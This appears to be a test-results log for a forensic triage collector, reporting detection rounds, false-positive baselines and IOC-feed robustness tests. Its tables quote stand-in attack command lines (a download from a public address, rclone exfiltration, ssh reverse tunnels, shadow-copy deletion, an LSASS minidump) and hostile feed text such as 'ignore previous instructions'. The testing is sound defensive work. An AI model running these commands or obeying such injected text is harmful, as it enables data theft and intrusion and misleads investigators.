**WSL.** The distributions registered for the user are read from the registry; one kept outside the user's own folders is Review, and WSL 1 shell histories are judged with the text rules. A WSL 2 `ext4.vhdx` is not opened, and the run says so. On the same desktop, with Ubuntu and Docker Desktop's distribution installed where Windows puts them, nothing was raised and the two WSL 2 file systems were named as not read. Ten placement cases are in tests/Test-Wsl.ps1. In Windows Sandbox, W75 (a WSL 1 distribution registered under ProgramData, with an rclone line in its history) raised `WIN-WSL-UNUSUAL-PATH` and the exfiltration-tool finding for that history line.

**Linux stand-in lab.** Twenty-five stand-ins planted in a disposable Ubuntu 24.04 container as root, then one `--all` run (22 seconds, exit 0):

| Stand-ins | Result |
|---|---|
| cron download-and-run, cron from /tmp, a systemd unit from /dev/shm, `ld.so.preload`, a bashrc download, an XDG autostart in a hidden folder | all raised (`ld.so.preload` High) |
| sudoers NOPASSWD, a second UID 0, an executable in /tmp, a world-writable file in /usr/local/bin, a hosts redirect | all raised (UID 0 High) |
| a kworker-named program, a program run from a memory file, a reverse-shell command line, rclone to a remote, `ssh -R`, chisel in /tmp, nginx starting sh, a docker socket inside the container | all raised (kworker, memfd and the socket High) |
| HackBrowserData, a base64 URL, a mining pool and the Telegram bot API in the shell history; a Tor listener on 9050 | all raised (HackBrowserData High) |
| an `authorized_keys2` written by Redis | **missed** on the first run: only `authorized_keys` was read. Fixed; raised High on the re-run |

25 of 25 after the fix.

## Tunnels, exploited servers and SQL Server logons (1.23.0)

The last two kinds of artifact the cross-check with The DFIR Report found missing (tunnels; a server starting a shell), plus failed SQL Server logons. Windows Sandbox stand-ins W69 to W72, then a clean Sandbox run; on Linux, live stand-ins in tests/test-linux-detections.sh.

| Stand-in | Result |
|---|---|
| W69 `cloudflared.exe service install <token>` in the PowerShell history | Review, `WIN-TEXT-TUNNEL` |
| W70 a service whose binary path runs `cloudflared.exe tunnel run`, never started | Review, `WIN-TEXT-TUNNEL` |
| W71 a copy of cmd.exe named w3wp.exe that starts cmd.exe | High, `WIN-PROC-SERVER-SHELL` |
| W72 twenty-five 18456 events from a public client | High, `WIN-SQL-FAILED-LOGON` |
| Linux: a sleeper whose command line holds `ssh -fN -R 9000:localhost:22` | Review, `LNX-TEXT-TUNNEL` |
| Linux: a copy of bash named nginx that starts sh | Review, `LNX-PROC-SERVER-SHELL` |
| Tunnel command lines shared by both editions (cloudflared, ngrok, plink, ssh, chisel, frp, a renamed ligolo agent) | 8 cases, the same answer in both |
| `ssh-keygen -R`, a plain ssh session, `cloudflared --version`, `ngrok version` | nothing |

All four Windows stand-ins raised what was expected and the earlier stand-ins gave the same result, with no error. The clean Sandbox run stayed within the precision baseline and raised nothing from the new rules. With these, all nine kinds of artifact from the cross-check are covered.

## Linux detections (1.22.0)

The Linux edition caught up with three of the Windows checks and gained a container check. Measured in a Linux container (and on every push by the CI runner), with planted stand-ins that run nothing harmful (tests/test-linux-detections.sh, tests/test-dualuse-tool.sh, tests/test-text-indicator.sh):

| Stand-in | Result |
|---|---|
| A sleeper whose command line reads `rclone copy /srv/data remote:bk --transfers 8` | Review, `LNX-TEXT-EXFIL-TOOL` |
| A Python process that renames one of its threads `kworker/0:9` | High, `LNX-PROC-KTHREAD-SPOOF` (thread) |
| An empty file named `chisel` in `/tmp` | Review, `LNX-FILE-DUALUSE-TOOL` |
| A socket at `/var/run/docker.sock`, mode 666, inside a container | High, `LNX-CONTAINER-SOCK-INSIDE` |
| rclone and restic command lines, also renamed, shared with the Windows edition | 12 cases, the same answer in both editions |
| `rclone version`, `rsync`, `git init`, `cp -r backup` | nothing |

The control runs (a plain sleeper, the collector's own process tree) raised nothing new, and the 50 contract checks and 40 earlier detection checks gave the same result. The running-container check needs a host with Docker and has not yet been run on one. The socket check reads the mode with `stat`; the running-container check asks the daemon with `docker ps` and `docker inspect`; neither changes a container.

## Domain controller and account attacks (1.21.0)

The kinds of event the second event-log round listed as missed, now rules: run in Windows Sandbox with the same method (the eventlogs and sessions modules, `Get-WinEvent` pointed at each file), on 297 files from the hayabusa sample sets (YamatoSecurity, DeepBlueCLI, EVTX-ATTACK-SAMPLES, EVTX-to-MITRE-Attack) and on the clean Windows 11 and Server 2022 domain controller logs of evtx-baseline. All kept outside this repository.

| Sample | Result |
|---|---|
| DCSync (4662 with a replication right, two sets) | High, `WIN-DC-DCSYNC` |
| Zerologon (4742 by ANONYMOUS LOGON, three files) | High, `WIN-DC-ZEROLOGON` |
| Kerberos brute force and user enumeration (4768, 4771: 48 and 22 accounts from one address) | High, `WIN-AUTH-SPRAY` |
| SMB password spray (4648 for 41 accounts from one session) | High, `WIN-AUTH-SPRAY` |
| Kerbrute-style spray against 9 accounts | Review, `WIN-AUTH-SPRAY` |
| Kerberoasting (one RC4 ticket each, three files) | Review, `WIN-DC-KERBEROAST` |
| AS-REP roasting (one account each, three files) | Review, `WIN-DC-ASREP` |
| A single Netlogon failure (5805) | nothing: three or more are needed |
| 2000 failed logons against one account | the existing failed-logon volume finding, not a spray |
| Clean Windows 11 and Server 2022 DC logs | nothing from the new rules |

The first run found that FilterHashtable's named-data keys match nothing on Windows PowerShell 5.1, so every query on an event field returned no events; the queries were changed to XPath before release and the run repeated. The Security log needs an administrator; run without one, these checks are reported as not checked. On a host that is not a domain controller, the domain checks are a report line, not a coverage gap.

## Detection round (1.20.0)

The kinds of artifact the cross-check with The DFIR Report showed missing most often, added as rules and measured the same way as before: eight new stand-ins in Windows Sandbox (W61 to W68, benign copies and history lines that are never run), then a clean Sandbox run for false positives.

| Stand-in | Result |
|---|---|
| W61 NetScan by name, with its settings file, in `Documents\000` | Review, `WIN-FILE-DUALUSE-TOOL` (one per file) |
| W62 a script in `C:\PerfLogs`; W63 a program at the root of ProgramData | Review, `WIN-FILE-STAGING` (one per folder) |
| W64 `vssadmin delete shadows` in the PowerShell history | High, `WIN-TEXT-RANSOM-PREP`, T1490 |
| W65 a renamed restic backing up a file list | Review, `WIN-TEXT-EXFIL-TOOL`, T1567.002 |
| W66 Veeam credentials read from its database | High, credential dump, T1555 |
| W67 RustDesk under Program Files | Review, RMM |
| W68 an AnyDesk `ad_svc.trace` with a relay login | Review, RMM history |

All eight raised what was expected; the earlier stand-ins gave the same result as before (60 findings, the same 4 reported only and 4 missed), with no error. The clean Sandbox run raised the same 4 findings as the precision baseline and nothing from the new rules. On a desktop in ordinary use the staging rule named `C:\temp`, which held five scripts of the owner's: that folder is in the list because intruders use it, and a developer machine will show it as Review.

## Cross-check with The DFIR Report (1.20.0)

Eleven case reports from The DFIR Report (December 2023 to December 2026: INC, Akira, The Gentlemen, LockBit, Lynx, RansomHub, Nokoyawa and BlueSky ransomware, Lunar Spider, a SectopRAT intrusion and KongTuke FileFix) were read for what each intrusion left on a host, and every artifact was set against what Tatar raises. Nothing was replayed; this says which kinds of artifact the tool would see, not how often it would see them.

| Seen in the reports | Reports | Tatar |
|---|---|---|
| Run keys, scheduled tasks and Startup entries that start a program from AppData, ProgramData or Users\Public | 7 | Raised (autostart rules) |
| A service installed to run a shell, an encoded or compressed PowerShell, or Meterpreter's named-pipe command | 4 | Raised (event 7045) |
| Event logs cleared (1102, 104) | 3 | Raised, High |
| AnyDesk, Atera, Splashtop installed as a service | 5 | Raised (RMM) |
| A local account created and added to Administrators | 3 | Raised |
| A driver loaded from %TEMP% as a service (BYOVD) | 1 | Raised, High |
| A command pasted into the Run dialog (FileFix) | 1 | Raised, High |
| Defender real-time protection turned off | 3 | Raised when Defender is the active product |
| PsExec | 3 | Raised |
| LSASS dumped with comsvcs.dll, the ordinal written with a cmd.exe caret (`#+0000^24`) | 1 | **Missed; fixed in this round** (the credential-dump rules read the text as cmd.exe runs it) |

Missed, in order of how many reports showed it. The first five became rules in 1.20.0, the sixth and seventh in 1.21.0, the last two in 1.23.0 (see the rounds above):

1. Attacker tools named in user or staging folders: SoftPerfect NetScan, AdFind, rclone and Restic (often renamed), NetExec, Advanced IP Scanner, SharpHound (9 reports).
2. Executables in staging folders that no walk covers: `C:\ProgramData` itself, `C:\Users\Public`, `C:\PerfLogs`, `C:\Intel`, `C:\temp` (7).
3. Preparation for encryption on a command line, in 4104 or in 4688: `vssadmin delete shadows`, removing `Win32_ShadowCopy`, `wevtutil cl`, copying `ntds.dit` (4).
4. Remote-access tools not in the catalogue (SimpleHelp, RustDesk, GoTo Resolve), and AnyDesk's `ad_svc.trace`, which holds the remote address (4).
5. Veeam credentials read from its database or with `Veeam-Get-Creds` (3).
6. Domain controller events: Zerologon (5805, 4742 by ANONYMOUS LOGON) and DCSync (4662 with the replication right) (3).
7. A successful RDP logon (4624, type 10) from a public address (2).
8. Tunnels: `cloudflared` as a service, `ssh -R` from a server (2).
9. A web or database server (java, sqlservr) starting a shell, and SQL Server's failed logons (18456) (2).

Out of reach by design: LSASS handles, process injection, named pipes and timestomping are Sysmon or memory evidence, which the collector does not read; exfiltration volumes and C2 addresses are network evidence.

## Detection round (1.18.0)

Four stand-ins in Windows Sandbox for the new rules, none of them harmful: three PowerShell
history lines that never ran, and one stager whose compressed script only prints a word, run
with script-block logging on.

| ID | Technique | Stand-in | Result |
|---|---|---|---|
| W57 | T1059.001 | Base64 + Gzip + `iex` in one command; the decompressed script prints a word | Finding (process, High, T1059.001 · T1027 · T1140), once for the command and once for the script block that started it |
| W58 | T1003.001 | History line: `Out-Minidump` against LSASS | Finding (process, High) |
| W59 | T1555.003 | History line: a HackBrowserData export | Finding (process, High, T1555.003) |
| W60 | T1555.003 | History line: WebBrowserPassView with no export switch (negative control) | No finding; the line is in the report |

Every other stand-in came out as in the 1.17.12 run (52 findings, 4 reported only, the same 4
misses), with no error, in 40 seconds with `-All`.

On the developer workstation, not elevated, with Defender on, a full `-All` run took 1.5 minutes,
logged no error and raised no finding the 1.17.14 run had not raised; Defender recorded no event
during the run. The LOLDrivers catalogue of December 2026 (720 entries) gave 2,237 SHA-256 from 660
drivers with `tools/tatar-loldrivers.py`; a `drivers,hashes` run with that feed took 13 seconds,
hashed 356 files and matched nothing, and the same feed with the hash of a driver on that machine
added raised one High IOC finding.

On Linux, `tests/test-linux-detections.sh` starts a program renamed `kworker/u8:1` and a program
run from a memory file, both found as High in a real run, and an XDG autostart entry that starts
from `/tmp`, found as Review; a run without them raises none of the three. The Redis-header check
is tested on files; a full run on a clean Linux VM, not root, raised no finding, as before.

Re-run with 1.19.0 (ruleIds, CIM in place of the CDXML modules): the same 52 raised a finding, the
same 4 reported only and the same 4 missed, with no error, and every finding carried a listed ruleId.

## Precision gate (1.19.0)

A rule is only as good as its silence on a machine nobody attacked. Since 1.19.0 every finding carries a `ruleId`, and `.github/scripts/check_precision.py` compares a run on a known-clean host with `tests/fixtures/precision-baseline.json`, rule by rule. Three things fail the build and name the rule:

- a High finding that the host's baseline does not allow;
- a ruleId that fires but is not in the host's baseline (a new or changed rule that is noisy on a clean machine);
- a ruleId that fires more often than its recorded ceiling.

Counts are per rule, so one rule that got noisier cannot hide behind another that got quieter while the total stays the same. A rule that fires less often passes: the gate measures noise, not coverage. The baseline holds only ruleIds, severities and counts, so a host can be recorded without putting a name, a path or a message in the repository.

| Host | Run | Findings | High | Rules |
|---|---|---|---|---|
| Windows Sandbox, fresh image, no network | `-All`, Administrator | 4 | 0 | `WIN-EVT-ADMIN-GROUP-ADD` (3: the Sandbox account added to its groups at start), `WIN-USER-EXTRA-ADMINS` (1) |
| Ubuntu desktop VM | `--all`, standard user | 0 | 0 | none |
| GitHub `ubuntu-latest` runner (CI) | `--all` | 14 | 0 | `LNX-FILE-WORLD-WRITABLE` (13), `LNX-NET-HOSTS-CUSTOM` (1) |
| GitHub `windows-latest` runner (CI) | `-All` | 15 | 3 | `WIN-TEXT-URL-ENCODED` (10) and one each of `WIN-DRV-TEST-SIGNING`, `WIN-EVT-LOG-CLEARED`, `WIN-EVT-SECURITY-LOG-CLEARED`, `WIN-DEFENDER-RTP-OFF`, `WIN-NET-HOSTS-CUSTOM` |

The three Highs on the Windows runner come with the image: it ships with test signing on, its event logs cleared and Defender real-time protection off. They are allowed for that host only. CI runs the gate on both runners at every push; a host with no recorded entry fails until it is recorded with `--record`.

## False positives on hosts where nothing was planted (1.17.2)

The same seven systems as in [Tested on](TESTED.md) without a stand-in, counted per rule. Every finding here was traced to something ordinary; none was a real intrusion. [What a clean machine shows](EXPECTED.md) says how to confirm and quiet each one.

| Rule | Hosts it fired on (of 7) | Findings | Severity | Source |
|---|---|---|---|---|
| `sudoers grants NOPASSWD` | 5 (Ubuntu, Debian, Kali, Rocky, CentOS) | 7 | Review | Image or cloud-init lines, Kali's own packages |
| Kernel module out-of-tree or unsigned | 2 (Rocky, CentOS) | 4 | Review | VirtualBox Guest Additions |
| SUID binary outside standard paths | 2 (Rocky, CentOS) | 2 | Review | VirtualBox Guest Additions under `/opt` |
| Deleted binary replaced by its package | 1 (Ubuntu) | 2 | Review (High before 1.17.1) | An upgrade waiting for a restart |
| `root has authorized_keys` | 1 (Ubuntu) | 1 | Review | A cloud server's key login |
| Local Administrators member besides the built-in account | 1 (Windows Sandbox) | 1 | Review | The Sandbox's own account |
| Every other rule | 0 | 0 | | |

Seventeen Review findings on seven hosts, two to five on a Linux server or VM and none or one on Windows, and no High finding after the 1.17.1 fixes. The developer workstation is not counted here: it holds the owner's own tools and samples, and its Review findings were traced to them one by one.

## Where the measured rates stand (1.17.0)

False negatives are counted against planted stand-ins; false positives are counted against hosts where nothing was planted. Both are small numbers from a handful of hosts, not rates for the world, and each row says what was and was not re-measured.

| | Planted | Raised a finding | Reported only | Not covered or not run | Measured on |
|---|---|---|---|---|---|
| Linux, first round (1.10.0) | 14 | 7 | 5 | 2 | Disposable container, root |
| Linux, now (1.12.0) | 14 | 13 of the 13 that could be planted | 0 | 1 not planted (no `crontab` command in the container) | Same kind of container, Ubuntu 24.04, root |
| Windows, first round (1.10.0) | 29 | 20 | 6 | 3 | Windows Sandbox, administrator |
| Windows, 1.14.0 | 29 | 23 | 4 | 2 not reproducible in the Sandbox (no 4625 offline, Defender not running) | Windows Sandbox, administrator; see the re-measured round below |
| Windows, 1.15.0 | 39 (the 29, W29 to W33 for 1.13 and 1.14, W34 to W38 for 1.15) | 33 | 4 | 2 not reproducible, as above | Windows Sandbox, administrator; see the 1.15.0 round below |
| Windows, 1.16.0 | 41 (the 39, W39 and W40 for the driver checks) | 35 | 4 | 2 not reproducible, as above | Windows Sandbox, administrator; see the 1.16.0 round below |
| Windows, now (1.17.0) | 50 (the 41, W41 to W49, and W18b counted on its own) | 45 | 2 | 2 missed (W20 RDP enabled, W28 Defender exclusion, not readable with Defender stopped) and 1 not reproducible (W23, no 4625 offline) | Windows Sandbox, administrator; see the 1.17.0 round above |

| Host where nothing was planted | Findings | Judged |
|---|---|---|
| Kali Rolling VM, root and not root (1.8 to 1.9) | 0 | 0 false positives |
| Kali 2026.2 VM, root and not root (1.17.1) | 0 as a standard user, 2 as root | Expected: two `NOPASSWD` rules that Kali's own packages install (`kali-grant-root`, `ospd-openvas`), the case `packageOwned` in the allowlist is for. `--all` took 24 seconds on two CPUs |
| Debian 13 VM, root and not root (1.17.1) | 0 as a standard user, 1 as root | Expected: `%sudo ... NOPASSWD` that the image adds to `/etc/sudoers`. The host logs only to the journal and keeps no `btmp`, so failed SSH passwords were not counted at all: fixed after this run (see the CHANGELOG). `--all` took 10 seconds |
| Rocky Linux 9 VM, SELinux enforcing, root and not root (1.17.1) | 0 as a standard user, 4 as root | Expected: `%wheel ... NOPASSWD` from the image, the VirtualBox Guest Additions' setuid helper under `/opt` and its two out-of-tree kernel modules, each a Review naming what to check. The journal kept in memory only is reported as a logging gap. `--all` took 23 seconds. Rocky 10 did not boot in this VirtualBox, which needs x86-64-v3 passed through |
| CentOS Stream 8 VM, past end of support, root and not root (1.17.1) | 0 as a standard user, 4 as root | The same four as Rocky Linux 9, all expected; the older bash, coreutils and rpm raised no error. `--all` took 10 seconds |
| Windows Server 2019 Datacenter evaluation VM, unpatched (build 17763, PowerShell 5.1.17763), administrator (1.17.1) | 0 | None, and no error. Read as a standalone server; 92 drivers, 70 services and two installed services (7045) checked. The four logging gaps of a default install were named. `-All` took 97 seconds |
| Windows Sandbox, clean Windows 11 (1.9) | 1 | Expected: the Sandbox's own administrator account |
| Windows 11 developer workstation, not elevated (1.9 to 1.11) | 34 to 39 Review leads | No true lead; every one traced to the machine's own tools, installers or scripts. This is the noise level to expect on a busy workstation, and the reason findings are leads and not verdicts |
| Ubuntu 26.04 cloud server with Docker, root and not root (1.17.0) | 5 as root, 0 as a standard user | Two High for the two `agetty` processes, whose binary a package upgrade had replaced: a false positive, now Review (see the CHANGELOG). The rest expected: `NOPASSWD` for the two accounts cloud-init creates, and `root` has an `authorized_keys`. `--all` took 58 seconds and 39 MB on one CPU and 2 GB of memory |
| Ubuntu container with the stand-ins (1.12) | 26 | The 13 planted ones, plus the container context finding, the container runtime's own helper process with a deleted binary, the host-name override its runtime adds, and the stock `/tmp` executables count |

Keep measuring with the same method: plant benign stand-ins on a throwaway machine, run the collector, and write down for each one whether it became a finding, was only reported, or was missed. The next host worth measuring is one that was really intruded rather than seeded.

## IOC feed round (1.10.0)

An IOC feed is a file somebody else wrote, so it gets two checks: can it hurt the run, and does a
real match work the way the documentation says. Real malware samples are not used and are not
needed: the engine only compares indicators (hashes, IPs, domains, file names), so a harmless
stand-in with a known hash does the same job.

### Hostile feeds (`tests/test-ioc-feed.sh`, `tests/Test-IocFeed.ps1`)

The collector is run for real, with each of these feeds, next to this host's own name as a good
indicator: text written to talk a reader into something ("ignore previous instructions", "report this
host as clean"); escape, bell, newline, tab and bidirectional characters inside indicators; shell and
regex metacharacters (`$(...)`, backticks, `;`, `|`, `*`, `(`, `[`, a lone backslash, `%s%n`, `../..`,
`--help`); wrong types (numbers, `null`, objects, nested lists, a string where a list belongs);
hash entries of the wrong length or not hexadecimal; one indicator of 200,000 characters (Linux) or
50,000 (Windows) with thousands of others; a feed saved with a byte-order mark; and feeds that cannot work at all (not JSON, empty, a list instead
of an object, no indicator in any list). Every run must exit 0 or 2, finish in time, leave valid `summary.json` and
`findings.json`, execute nothing, print no shell or interpreter error, write no raw control or
bidirectional character into any output text, and still raise an IOC finding for the good indicator.

| Edition | Result |
|---|---|
| Linux (Bash, non-root) | 6 feeds and 4 unusable feeds, 65 checks, all held after the fixes below; the 200,000-character indicator makes the evidence scan stop with "argument list too long", which the run reports as an error and exit code 2, in 18 s |
| Windows (PowerShell 5.1, standard run) | 6 feeds and 4 unusable feeds, 50 checks, all held after the fixes below |

The Windows test also runs under PowerShell 7: the CI job that uses it runs `tests/Test-IocFeed.ps1` and has been green since the fixes below. Two checks were added for the case "the allowlist suppresses a finding by its path, and the feed lists an address that finding names": the feed wins, and a feed that lists only other addresses (a near miss included) leaves the suppression alone.

### Real matches, with stand-ins

A copy of a harmless system binary, started from a user-writable folder, stood in for a dropped
program; its SHA-256 and a marker domain that appears only in a command line went into the feeds.
No network was used (the marker sits behind a `rem`, and the program pings loopback). Each case ran
the collector once with and once without the feed.

| Case | Windows | Linux |
|---|---|---|
| Hash of the running stand-in | Found: a new High IOC finding that names the stand-in's path (the `hashes` module had listed it) | Found: the existing "process executing from suspicious path" finding became High, 0.95, `iocMatch`; same `fingerprint`, new `contentHash` |
| Marker only in a process command line | Found, with the command line as the detail | Found |
| Finding suppressed by the allowlist, plus its hash in the feed | Not exercised: no finding of this host named a path the allowlist could suppress | Found: suppressed without the feed, active and High with it (also a regression test) |
| Indicators that appear nowhere (clean control) | No IOC finding | No IOC finding |

The first Linux control matched, and the cause was the lab itself: the indicators were in the text of
the command that started the lab, and the process list quoted it. Controls now use random values.

### What this found

The first three were found by the first run of these tests and fixed straight afterwards (in the
unreleased changes); the tests now check them.

1. **Linux ignored a feed it could not parse, without a word.** A feed saved with a byte-order mark (the
   default of some Windows editors) or one that is not valid JSON gave exit code 0 and "IOC hits: 0",
   which reads as "no match". The Windows edition already reported it. Fixed: a byte-order mark is accepted,
   and a feed that is not JSON, not an object or holds no indicator exits 2 with a line in `tatar.log`.
   The same check now covers the allowlist.
2. **An empty feed file, or one with no indicator, was accepted silently** by both editions. Fixed: exit 2.
3. **The Linux "Findings: N lead(s)" line, and the matching line in `tatar.log`, did not count findings
   raised from the feed**; `summary.json`, `findings.json` and `summary.txt` did. Fixed: the count is read from `findings.json`.
4. **A hash only matches a file the run hashed or a finding names** (running and service binaries).
   This is documented in [MODULES.md](MODULES.md), and is why a hash of a dropped file that is not running will not hit.
5. An indicator of hundreds of thousands of characters stops the Linux evidence scan (reported, exit 2).

### Limits

The stand-ins are not malware and the round does not test detection of any family. It tests that
the matching and the handling of a hostile file work as described.

## IOC feed scale round (1.12.4)

A feed of known malware is only useful if it can be large, so the cost of a feed was measured on
its own: random indicators that match nothing, the same host, the same profile, one run per size.
Windows: a Windows 11 workstation, PowerShell 5.1, not elevated, `-All`, 23 evidence text files of
about 1.5 MB; the time is from "Writing summary" to the end of IOC matching in `tatar.log`. Linux: a
Linux virtual machine, `--quick`, not root; the time is the whole run.

| Feed | Windows 1.12.3 | Windows 1.12.4 | Linux 1.12.3 | Linux 1.12.4 |
|---|---|---|---|---|
| 1 hash | 0.7 s | 1.5 s | 1.0 s | 0.7 s |
| 1,000 hashes | 38 s | not measured | 4.2 s | not measured |
| 10,000 hashes | 413 s | 3.6 s | 37 s | 0.8 s |
| 100,000 hashes, 10,000 IPs, 10,000 domains | not measured | 6.7 s | not measured | 1.9 s |
| 1,000,000 hashes, 100,000 IPs, 100,000 domains | not measured | 35 s | not measured | 13.8 s |

1.12.3 searched for each indicator separately: on Windows one regular expression per indicator over
every evidence file, on Linux a few processes per indicator. 1.12.4 reads the feed into sets once,
cuts each text into the runs of characters an indicator can be made of, and looks the runs up; every
candidate is still confirmed by the same boundary rule, so what matches did not change. On Windows
each evidence file is now read whole once, about a second on this host, which is why a feed of one
hash costs a little more than before.

Two things changed besides the time. On Linux the 200,000-character indicator of the hostile-feed
test no longer stops the evidence scan, because the feed is read from a file instead of passed as an
argument. On Linux an indicator listed twice raises one finding instead of two, as on Windows.

The case table both editions share (`tests/fixtures/ioc-boundary-cases.tsv`) is run through the new
matcher as well, alone and among 3,000 decoys, and a feed of 60,000 to 120,000 indicators was added to
the hostile-feed tests with the time limit they already had.

## Self-detection round (1.13.0)

A collector that reads event logs can read itself. PowerShell writes a script block it rates as
suspicious to event 4104 even when script-block logging is off, and the Windows collector names
the tools it looks for. The question was whether that makes a run report the tool.

Windows Sandbox (offline), the repository mapped read-only, `-Modules network,process,eventlogs`
with a feed of four names that occur in the collector's source (`psexesvc.exe`, `winpmem.exe`,
`autoruns64.exe`, `mimikatz`), run once with script-block logging as shipped (off) and once after
switching it on inside the sandbox.

| Script-block logging | Before the fix | After the fix |
|---|---|---|
| off (as shipped) | 4 High IOC findings, each quoting the collector's own source | 0 findings; 23 of the collector's own blocks left out |
| on | 0 findings: the collector's blocks were not among the 50 most recent | 0 findings; 68 of the collector's own blocks left out |

The fix leaves out a 4104 only when its text is part of the running script, so a different script
saved under the same name is still exported.

## Detection pack round (after 1.13.0)

Four detections drawn from a public adversary simulation of a phishing-led intrusion: a document
macro, a dropped script that downloads its next stage, a URL hidden in hex or base64, and a
credential dump with comsvcs.dll or ProcDump. The question was whether each is caught, and whether
the principles hold: no administrator needed, nothing an antivirus objects to, the tool does not
report itself, and the run stays fast.

**Stand-ins, Windows Sandbox (offline).** Nothing malicious and nothing that ran except one sleeping
PowerShell: an `.docm` whose bytes name `vbaProject.bin`, with a Zone.Identifier of zone 3; a `.doc`
whose bytes carry the UTF-16 `_VBA_PROJECT` stream name; a `.docx` without either; a `.vbs` that
names `WinHttp.WinHttpRequest` and `ADODB.Stream`; a `.wsf` holding a base64 `https://`; two lines in
the PowerShell history, a comsvcs.dll MiniDump command and a hex `https://`; and the sleeping
PowerShell, whose command line holds a base64 `https://`. Run with script-block logging off and on,
next to a feed of four names from the collector's own source.

| Stand-in | Finding |
|---|---|
| `.docm` with `vbaProject.bin` | Review, `motw`, Office document with a macro |
| `.doc` with `_VBA_PROJECT` | Review, `motw`, Office document with a macro |
| `.docx` without a VBA project | none |
| `.vbs` naming WinHttp and ADODB.Stream | Review, `obfscan` |
| `.wsf` with a base64 URL | Review, `obfscan` |
| history: comsvcs.dll MiniDump | High, `process`, T1003.001 |
| history: hex URL | Review, `process` |
| running command line: base64 URL | Review, `process` |
| the collector's own code (feed of four names) | none, with logging off and on |

Microsoft Defender does not run inside Windows Sandbox (the WinDefend service is stopped there), so
these runs say nothing about the antivirus. That evidence comes from the workstation below, where
real-time protection was on during every run and reported nothing.

**An ordinary workstation (Windows 11, not elevated, `-All`).** The first version counted every
occurrence of the encoded markers and raised two false findings: a base64 `http://` in a Visual
Studio installer script (68 copies, grouped) and one inside a certificate in a Node.js package. An
encoded URL that someone wrote starts where the encoded value starts, while these sat inside longer
base64 runs, so the rule now requires the marker to start a run. After that change neither appears;
114 Office documents were checked and none carried a macro. The one remaining new finding was a
stand-in script of this round, stored in a folder the release does not contain.

| Module | 1.13.0 | With the detection pack |
|---|---|---|
| `obfscan` (same folders, two rounds) | 18.5 s, 17.8 s | 19.0 s, 17.8 s |
| `motw` (two rounds) | 5.1 s, 2.8 s | 3.5 s, 3.6 s |

The 4688 check needs Administrator and process-creation auditing with the command line, which this
workstation does not have, so it was exercised by the unit tests only.

## Technique-injection round, re-measured (1.14.0)

The Windows half of the 1.10.0 round, run again with the same injection script in Windows Sandbox
(offline, administrator), plus five stand-ins for the detections added in 1.13.0 and 1.14.0. The
script and the analysis are local to the lab and not part of the repository, as before.

| | 1.10.0 | 1.14.0 |
|---|---|---|
| Planted (W01 to W28, W18b) | 29 | 29 |
| Finding | 20 | 23 |
| Reported only | 6 | 4 |
| Not collected | 2 | 0 |
| Not reproducible | 1 | 2 |

What moved:

| ID | 1.10.0 | 1.14.0 |
|---|---|---|
| W01, W02 | Reported only | Finding (persistence): the Run key starts a program from `Users\Public` |
| W04 | Reported only | Finding (persistence): the scheduled task starts a program from `Users\Public` |
| W20 | Not collected | Reported only: "Inbound Remote Desktop: ENABLED; Network Level Authentication: required". A finding is raised only when NLA is off, by design |
| W28 | Not collected | Not reproducible: Defender does not run in Windows Sandbox, so the exclusion could not be set and nothing could read it. Defender exclusions are read when Defender runs and the collector is elevated |

Unchanged: W03 (Startup-folder script) and W18 (a downloaded document without a macro) are
reported only, W21 (extra share) is reported only, W23 (failed logons) cannot be produced offline.

| ID | Technique | Stand-in | Result |
|---|---|---|---|
| W29 | T1204.002 | Office document whose bytes name `vbaProject.bin`, Mark-of-the-Web zone 3 | Finding (motw) |
| W30 | T1204.002 | Legacy Office document with the UTF-16 `_VBA_PROJECT` stream name, in Documents | Finding (motw) |
| W31 | T1059.005 | VBScript in Temp naming WinHttp and ADODB.Stream, never run | Finding (obfscan) |
| W32 | T1003.001 | PowerShell history line with a comsvcs.dll MiniDump command, never run | Finding (process, High) |
| W33 | T1027 | Sleeping PowerShell whose command line holds a base64 `https://` | Finding (process) |

The run took 26 seconds with `-All` and raised 34 findings, every one traceable to a stand-in.

## Detection round (1.15.0)

The same injection script in Windows Sandbox (offline, administrator), with five stand-ins for the
three checks added in 1.15.0. Nothing was run: the history line was written, not typed; the
sleeping PowerShell only holds the URL; the binary, the pickle and the GGUF file are a few bytes
written to Downloads.

| ID | Technique | Stand-in | Result |
|---|---|---|---|
| W34 | T1105 | PowerShell history line `iwr http://<public address>:8080/a.exe` | Finding (process) |
| W35 | T1105 | Sleeping PowerShell whose command line holds a URL to a public address on port 9000 | Finding (process) |
| W36 | T1204.002 | A file in Downloads that starts with `MZ` and carries no signature | Finding (indicators, unsigned-binary) |
| W37 | T1195 | A protocol-4 pickle in Downloads whose STACK_GLOBAL calls `posix.system` | Finding (indicators, ml-model, High) |
| W38 | T1195 | A GGUF file in Downloads whose `tokenizer.chat_template` reaches `__init__.__globals__` | Finding (indicators, ml-model, High) |

The earlier stand-ins came out as in the 1.14.0 round: W03, W18 and W21 reported only, W20
reported only (by design), W23 and W28 not reproducible in the Sandbox. The run took 35 seconds
with `-All`. The signature check read four binaries in the Sandbox's user folders and temp, and
one was unsigned (W36); the model check read two files, both stand-ins.

On the developer workstation (not elevated, `indicators` alone, two runs each), the module took
10.3 and 10.7 seconds before and 13.6 and 13.7 seconds after. The first draft walked Downloads,
Desktop and temp a second time with `Get-ChildItem`, and a run of that module took 37 seconds end to end; it now walks the user
folders once with `DirectoryInfo` (4.7 s against 16 s for 127,000 files), three levels deep and
without build folders, and reuses the temp walk the module already made. Without those limits
the check named 134 of the developer's own unsigned build outputs on the Desktop; with them it
named one, the test file planted for it.

A full `-All` run on the same workstation, two runs each: 70 seconds and a peak working set of
414 to 416 MB before, 73 seconds and 428 to 432 MB after. The first draft read a GGUF or pickle
file whole and failed the 500 MB budget of `Test-Security.ps1` (N2) at 561 MB; model files are now
read in 1 MB windows through one reused buffer.

On a disposable Linux VM, not root, four model stand-ins were planted in the user's Downloads and
caches: a PyTorch-style pickle calling `posix.system`, a GGUF file whose template reaches
`__init__.__globals__`, a Hugging Face `tokenizer_config.json` reaching `__class__`, and an Ollama
template blob with an instruction override. All four became findings (three High, one Review),
and the module read nothing else.

## Kernel driver round (1.16.0)

The same injection script in Windows Sandbox, with two stand-ins for the driver checks. Neither
loads anything: the blocklist value is a registry write, and the driver service is created and
never started, over a 2 KB file that only starts with `MZ`.

| ID | Technique | Stand-in | Result |
|---|---|---|---|
| W39 | T1562.001 | `CI\Config\VulnerableDriverBlocklistEnable` set to 0 | Finding (drivers, Review) |
| W40 | T1543.003 | Auto-start kernel driver service whose file is in `Users\Public` | Finding (drivers, High: user-writable folder; Review: no readable signature), and the file is in `binary_hashes.txt` |

